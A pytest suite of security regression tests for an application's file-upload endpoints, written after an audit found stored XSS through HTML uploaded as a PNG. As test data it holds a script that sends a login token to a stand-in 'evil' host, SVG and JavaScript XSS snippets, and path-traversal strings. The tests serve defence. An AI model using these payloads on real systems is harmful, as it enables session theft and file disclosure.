"""Security regression tests for file uploads (audit finding R4, 13-11-2026).

R4: an HTML file uploaded as "image/png" was accepted, stored under the public
/uploads static mount and served WITHOUT authentication as text/html — stored XSS
on the app's own origin (login tokens live in localStorage).
"""
import io
import uuid
from pathlib import Path

import pytest
from PIL import Image, PngImagePlugin

from app.core import uploads
from app.core.config import settings
from tests._required import employee_required
from tests._unique import uniq

pytestmark = pytest.mark.asyncio

HTML = b"<html><body><script>fetch('//evil/'+localStorage.silvix_access)</script></body></html>"
SVG = (b'<?xml version="1.0"?><svg xmlns="http://www.w3.org/2000/svg">'
       b"<script>alert(document.domain)</script></svg>")
PDF = b"%PDF-1.4\n1 0 obj<</Type/Catalog/Pages 2 0 R>>endobj\ntrailer<</Root 1 0 R>>\n%%EOF\n"


def _h(t):
    return {"Authorization": f"Bearer {t}"}


def _png(size=(8, 8), *, alpha=False, text: str | None = None) -> bytes:
    img = Image.new("RGBA" if alpha else "RGB", size, (200, 30, 30, 128) if alpha else (200, 30, 30))
    info = PngImagePlugin.PngInfo()
    if text:
        info.add_text("Comment", text)
    out = io.BytesIO()
    img.save(out, format="PNG", pnginfo=info)
    return out.getvalue()


def _jpeg() -> bytes:
    out = io.BytesIO()
    Image.new("RGB", (8, 8), (10, 120, 40)).save(out, format="JPEG")
    return out.getvalue()


def _stored_files() -> set[Path]:
    root = uploads.storage_root()
    return {p for p in root.rglob("*") if p.is_file()} if root.exists() else set()


async def _employee(client, h) -> dict:
    branch = (await client.get("/api/branches", headers=h)).json()[0]["id"]
    r = await client.post("/api/employees", headers=h, json={
        "name": f"Upload Test {uniq(5)}", "contact_number": "9000000777",
        "branch_id": branch, "default_branch_id": branch, **await employee_required(client, h)})
    assert r.status_code == 201, r.text
    return r.json()


async def _login(client, h, perms) -> str:
    roles = {r["name"]: r["id"] for r in (await client.get("/api/rbac/roles", headers=h)).json()}
    name = f"up{uuid.uuid4().hex[:8]}"
    r = await client.post("/api/rbac/users", headers=h, json={
        "username": name, "password": "secret123", "role_id": roles["Employee"], "permission_codes": perms})
    assert r.status_code == 201, r.text
    return (await client.post("/api/auth/login", data={"username": name, "password": "secret123"})).json()["access_token"]


def _assert_safe_headers(r, *, attachment: bool, ext: str):
    assert r.headers["x-content-type-options"] == "nosniff"
    assert "sandbox" in r.headers["content-security-policy"]
    assert "default-src 'none'" in r.headers["content-security-policy"]
    assert r.headers["cache-control"] == "private, no-store"
    disp = r.headers["content-disposition"]
    assert disp.startswith("attachment;" if attachment else "inline;"), disp
    assert disp.endswith(f'{ext}"'), disp
    assert "html" not in r.headers["content-type"]


# 0. The original exploit no longer works -----------------------------------------
async def test_original_r4_exploit_is_blocked(client, admin_token):
    h = _h(admin_token)
    emp = await _employee(client, h)
    before = _stored_files()
    r = await client.post(f"/api/employees/{emp['id']}/photo", headers=h,
                          files={"file": ("evil.html", HTML, "image/png")})
    assert r.status_code == 415, r.text
    assert _stored_files() == before  # nothing written
    # and there is no public static route for uploaded files any more
    assert (await client.get("/uploads/employees/1/anything.html")).status_code == 404


# 1. Normal authorised image upload ------------------------------------------------
async def test_authorized_image_upload_is_reencoded_and_served_safely(client, admin_token):
    h = _h(admin_token)
    emp = await _employee(client, h)
    r = await client.post(f"/api/employees/{emp['id']}/photo", headers=h,
                          files={"file": ("me.png", _png(text="<script>alert(1)</script>"), "image/png")})
    assert r.status_code == 200, r.text
    url = r.json()["photo_path"]
    assert url.startswith(f"/api/employees/{emp['id']}/photo")
    detail = (await client.get(f"/api/employees/{emp['id']}", headers=h)).json()
    assert detail["photo_path"] == url  # profile exposes the protected URL, not a path

    got = await client.get(url, headers=h)
    assert got.status_code == 200
    assert got.headers["content-type"] == "image/jpeg"  # opaque image re-encoded to JPEG
    _assert_safe_headers(got, attachment=False, ext=".jpg")
    assert b"<script>" not in got.content  # metadata payload stripped by re-encoding
    assert Image.open(io.BytesIO(got.content)).size == (8, 8)

    # transparency is preserved as PNG
    r = await client.post(f"/api/employees/{emp['id']}/photo", headers=h,
                          files={"file": ("me.png", _png(alpha=True), "image/png")})
    got = await client.get(r.json()["photo_path"], headers=h)
    assert got.headers["content-type"] == "image/png"

    # JPEG and WebP inputs are accepted too
    r = await client.post(f"/api/employees/{emp['id']}/photo", headers=h,
                          files={"file": ("me.jpg", _jpeg(), "image/jpeg")})
    assert r.status_code == 200, r.text
    webp = io.BytesIO()
    Image.new("RGB", (8, 8)).save(webp, format="WEBP")
    r = await client.post(f"/api/employees/{emp['id']}/photo", headers=h,
                          files={"file": ("me.webp", webp.getvalue(), "image/webp")})
    assert r.status_code == 200, r.text


# 2. Unauthorised upload ------------------------------------------------------------
async def test_upload_requires_login_and_permission(client, admin_token):
    h = _h(admin_token)
    emp = await _employee(client, h)
    reader = await _login(client, h, ["employee:read"])
    before = _stored_files()
    files = {"file": ("me.png", _png(), "image/png")}
    assert (await client.post(f"/api/employees/{emp['id']}/photo", files=files)).status_code == 401
    assert (await client.post(f"/api/employees/{emp['id']}/photo", headers=_h(reader), files=files)).status_code == 403
    assert (await client.post(f"/api/employees/{emp['id']}/documents", headers=_h(reader),
                              files={"file": ("d.pdf", PDF, "application/pdf")})).status_code == 403
    assert _stored_files() == before


# 3. HTML disguised as PNG ----------------------------------------------------------
@pytest.mark.parametrize("filename", ["evil.png", "evil.html", "evil.png.html", "evil"])
async def test_html_disguised_as_png_is_rejected(client, admin_token, filename):
    h = _h(admin_token)
    emp = await _employee(client, h)
    for endpoint, field in ((f"/api/employees/{emp['id']}/photo", "file"),
                            (f"/api/employees/{emp['id']}/documents", "file")):
        r = await client.post(endpoint, headers=h, files={field: (filename, HTML, "image/png")})
        assert r.status_code == 415, (endpoint, r.text)
    # HTML that merely starts with a PNG signature (polyglot) fails image decoding
    r = await client.post(f"/api/employees/{emp['id']}/photo", headers=h,
                          files={"file": ("poly.png", b"\x89PNG\r\n\x1a\n" + HTML, "image/png")})
    assert r.status_code == 415


# 4. JavaScript ---------------------------------------------------------------------
async def test_javascript_upload_is_rejected(client, admin_token):
    h = _h(admin_token)
    emp = await _employee(client, h)
    js = b"alert(document.cookie)"
    for ctype in ("application/javascript", "text/javascript", "image/png", "application/pdf"):
        for endpoint in (f"/api/employees/{emp['id']}/photo", f"/api/employees/{emp['id']}/documents"):
            r = await client.post(endpoint, headers=h, files={"file": ("a.js", js, ctype)})
            assert r.status_code == 415, (ctype, endpoint, r.text)


# 5. Unsafe SVG ---------------------------------------------------------------------
async def test_svg_is_rejected(client, admin_token):
    h = _h(admin_token)
    emp = await _employee(client, h)
    for ctype in ("image/svg+xml", "image/png"):
        for endpoint in (f"/api/employees/{emp['id']}/photo", f"/api/employees/{emp['id']}/documents"):
            r = await client.post(endpoint, headers=h, files={"file": ("x.svg", SVG, ctype)})
            assert r.status_code == 415, (ctype, endpoint, r.text)


# 6. Incorrect / mismatched MIME type -----------------------------------------------
async def test_incorrect_mime_type_is_rejected(client, admin_token):
    h = _h(admin_token)
    emp = await _employee(client, h)
    photo = f"/api/employees/{emp['id']}/photo"
    cases = [
        ("real PNG declared as JPEG", ("a.png", _png(), "image/jpeg")),
        ("real PNG declared as octet-stream", ("a.png", _png(), "application/octet-stream")),
        ("PDF to the photo endpoint", ("a.pdf", PDF, "application/pdf")),
        ("PDF declared as PNG", ("a.png", PDF, "image/png")),
        ("text/plain", ("a.txt", b"hello", "text/plain")),
    ]
    for label, file in cases:
        r = await client.post(photo, headers=h, files={"file": file})
        assert r.status_code == 415, (label, r.text)
    # A PDF that only has the magic header (truncated / not a PDF) is refused
    r = await client.post(f"/api/employees/{emp['id']}/documents", headers=h,
                          files={"file": ("x.pdf", b"%PDF-1.4 <script>", "application/pdf")})
    assert r.status_code == 415


# 7. Oversized ----------------------------------------------------------------------
async def test_oversized_upload_is_rejected(client, admin_token, monkeypatch):
    h = _h(admin_token)
    emp = await _employee(client, h)
    monkeypatch.setattr(settings, "max_upload_mb", 1)
    big = b"\x89PNG\r\n\x1a\n" + b"\0" * (1024 * 1024 + 10)
    before = _stored_files()
    r = await client.post(f"/api/employees/{emp['id']}/photo", headers=h,
                          files={"file": ("big.png", big, "image/png")})
    assert r.status_code == 413, r.text
    r = await client.post(f"/api/employees/{emp['id']}/documents", headers=h,
                          files={"file": ("big.pdf", b"%PDF-" + b"0" * (1024 * 1024 + 10), "application/pdf")})
    assert r.status_code == 413
    assert _stored_files() == before


# 8. Path traversal -----------------------------------------------------------------
async def test_path_traversal_is_impossible(client, admin_token):
    h = _h(admin_token)
    emp = await _employee(client, h)
    root = uploads.storage_root()
    # a hostile client filename never influences where the file is written
    before = _stored_files()
    r = await client.post(f"/api/employees/{emp['id']}/documents", headers=h,
                          files={"file": ("../../../../app/main.pdf", PDF, "application/pdf")})
    assert r.status_code == 201, r.text
    assert r.json()["title"] == "main.pdf"  # display title only; path parts dropped
    (new,) = _stored_files() - before
    assert new.resolve().is_relative_to(root)
    assert new.parent == root / "employee_documents" / str(emp["id"])
    assert len(new.stem) == 32 and new.suffix == ".pdf"  # server-generated name

    # stored keys that are not server-generated resolve to nothing
    for bad in ("../../app/main.py", "employee_photos/1/../../../../etc/passwd",
                "/etc/passwd", "C:\\Windows\\win.ini", "/uploads/employees/1/x.jpg",
                f"employee_photos/{emp['id']}/{'a' * 32}.html"):
        assert not uploads.has_file(bad), bad

    # even a tampered DB row can't make the API serve an arbitrary file
    from sqlalchemy import update

    from app.core.database import AsyncSessionLocal
    from app.modules.employees.models import Employee

    async with AsyncSessionLocal() as s:
        await s.execute(update(Employee).where(Employee.id == emp["id"]).values(photo_path="../../app/main.py"))
        await s.commit()
    assert (await client.get(f"/api/employees/{emp['id']}/photo", headers=h)).status_code == 404
    # path-like ids in the URL never reach a handler: the encoded slashes are decoded before
    # routing, so the path matches no route (404) and no file is served
    r = await client.get(f"/api/employees/{emp['id']}/documents/..%2F..%2Fmain/file", headers=h)
    assert r.status_code == 404, r.text


# 9 + 10. Document retrieval authorisation ------------------------------------------
async def test_document_retrieval_requires_authorisation(client, admin_token):
    h = _h(admin_token)
    emp = await _employee(client, h)
    doc = (await client.post(f"/api/employees/{emp['id']}/documents", headers=h, data={"title": "Aadhaar"},
                             files={"file": ("aadhaar.pdf", PDF, "application/pdf")})).json()
    url = doc["file_path"]
    assert url == f"/api/employees/{emp['id']}/documents/{doc['id']}/file"

    outsider = await _login(client, h, ["customer:read"])
    assert (await client.get(url)).status_code == 401
    assert (await client.get(url, headers=_h(outsider))).status_code == 403
    other = await _employee(client, h)  # a document id under the wrong employee
    assert (await client.get(f"/api/employees/{other['id']}/documents/{doc['id']}/file", headers=h)).status_code == 404

    reader = await _login(client, h, ["employee:read"])
    got = await client.get(url, headers=_h(reader))
    assert got.status_code == 200
    assert got.content == PDF
    listed = (await client.get(f"/api/employees/{emp['id']}/documents", headers=_h(reader))).json()
    assert [d["file_path"] for d in listed] == [url]  # never a storage path

    # deleted document -> gone
    await client.delete(f"/api/employees/{emp['id']}/documents/{doc['id']}", headers=h)
    assert (await client.get(url, headers=h)).status_code == 404


# 11. Safe response headers ---------------------------------------------------------
async def test_document_responses_force_download_with_safe_headers(client, admin_token):
    h = _h(admin_token)
    emp = await _employee(client, h)
    pdf = (await client.post(f"/api/employees/{emp['id']}/documents", headers=h, data={"title": 'PAN "card"; x'},
                             files={"file": ("pan.pdf", PDF, "application/pdf")})).json()
    r = await client.get(pdf["file_path"], headers=h)
    assert r.headers["content-type"] == "application/pdf"
    _assert_safe_headers(r, attachment=True, ext=".pdf")
    assert '"' not in r.headers["content-disposition"].split('filename="', 1)[1][:-1]  # quotes stripped

    img = (await client.post(f"/api/employees/{emp['id']}/documents", headers=h,
                             files={"file": ("id.png", _png(), "image/png")})).json()
    r = await client.get(img["file_path"], headers=h)
    assert r.headers["content-type"] == "image/jpeg"
    _assert_safe_headers(r, attachment=True, ext=".jpg")  # documents are always downloads


# Purchase bill image uses the same pipeline ----------------------------------------
async def test_purchase_bill_image_is_private_and_validated(client, admin_token):
    from tests.test_qa_regressions import _ctx, _payload

    h = _h(admin_token)
    c = await _ctx(client, h)
    draft = (await client.post("/api/purchases", headers=h, json=_payload(c))).json()
    r = await client.post(f"/api/purchases/{draft['id']}/image", headers=h,
                          files={"file": ("bill.html", HTML, "image/png")})
    assert r.status_code == 415
    r = await client.post(f"/api/purchases/{draft['id']}/image", headers=h,
                          files={"file": ("bill.jpg", _jpeg(), "image/jpeg")})
    assert r.status_code == 200, r.text
    url = r.json()["path"]
    assert url.startswith(f"/api/purchases/{draft['id']}/image")
    assert (await client.get(f"/api/purchases/{draft['id']}", headers=h)).json()["image_path"] == url
    assert (await client.get(url)).status_code == 401
    got = await client.get(url, headers=h)
    assert got.status_code == 200 and got.headers["content-type"] == "image/jpeg"
    _assert_safe_headers(got, attachment=False, ext=".jpg")

    # a refused change (posted purchase, no reason) leaves no orphan file behind
    posted = (await client.post(f"/api/purchases/{draft['id']}/post", headers=h)).json()
    before = _stored_files()
    r = await client.post(f"/api/purchases/{posted['id']}/image", headers=h,
                          files={"file": ("bill2.jpg", _jpeg(), "image/jpeg")})
    assert r.status_code == 422
    assert _stored_files() == before


# Final review (R4): metadata survived JPEG re-encoding; body size was unbounded ----
async def test_reencoding_strips_all_metadata(client, admin_token):
    """Pillow re-emits the JPEG COM comment and ICC profile from .info on save; the
    stored image must carry pixels only."""
    from PIL import ImageCms

    h = _h(admin_token)
    emp = await _employee(client, h)
    payload = b"<script>alert(1)</script>"
    icc = ImageCms.ImageCmsProfile(ImageCms.createProfile("sRGB")).tobytes()
    exif = Image.Exif()
    exif[0x010E] = payload.decode()  # ImageDescription

    jpg = io.BytesIO()
    Image.new("RGB", (16, 16)).save(jpg, format="JPEG", comment=payload, exif=exif.tobytes(), icc_profile=icc)
    png = io.BytesIO()
    info = PngImagePlugin.PngInfo()
    info.add_text("Comment", payload.decode())
    Image.new("RGBA", (16, 16), (1, 2, 3, 50)).save(png, format="PNG", pnginfo=info, icc_profile=icc,
                                                    exif=exif.tobytes())
    for name, data, ctype in (("a.jpg", jpg.getvalue(), "image/jpeg"), ("a.png", png.getvalue(), "image/png")):
        assert payload in data
        r = await client.post(f"/api/employees/{emp['id']}/photo", headers=h, files={"file": (name, data, ctype)})
        assert r.status_code == 200, r.text
        stored = (await client.get(r.json()["photo_path"], headers=h)).content
        assert payload not in stored, name
        meta = Image.open(io.BytesIO(stored)).info
        assert not {"comment", "icc_profile", "exif"} & set(meta), (name, sorted(meta))


async def test_oversized_body_rejected_before_parsing_and_auth(client, admin_token, monkeypatch):
    """FastAPI parses (and spools) the whole multipart body before auth runs, so the
    size limit must apply first: an anonymous 2 MB body gets 413, not a 401 after
    reading everything."""
    monkeypatch.setattr(settings, "max_upload_mb", 1)
    big = b"\x89PNG\r\n\x1a\n" + b"\0" * (2 * 1024 * 1024)
    r = await client.post("/api/employees/1/photo", files={"file": ("big.png", big, "image/png")})
    assert r.status_code == 413, r.text
    assert r.json()["code"] == "file_too_large"

    # Without a Content-Length (chunked), reading stops at the limit.
    boundary = "b0undary"
    head = (f'--{boundary}\r\nContent-Disposition: form-data; name="file"; filename="big.png"\r\n'
            "Content-Type: image/png\r\n\r\n").encode()

    async def chunks():
        yield head
        for _ in range(64):
            yield b"\0" * 65536  # 4 MB total
        yield f"\r\n--{boundary}--\r\n".encode()

    r = await client.post("/api/employees/1/photo", content=chunks(),
                          headers={"Content-Type": f"multipart/form-data; boundary={boundary}"})
    assert r.status_code == 413, r.text

    # Normal-sized uploads are unaffected.
    h = _h(admin_token)
    emp = await _employee(client, h)
    r = await client.post(f"/api/employees/{emp['id']}/photo", headers=h, files={"file": ("ok.png", _png(), "image/png")})
    assert r.status_code == 200, r.text
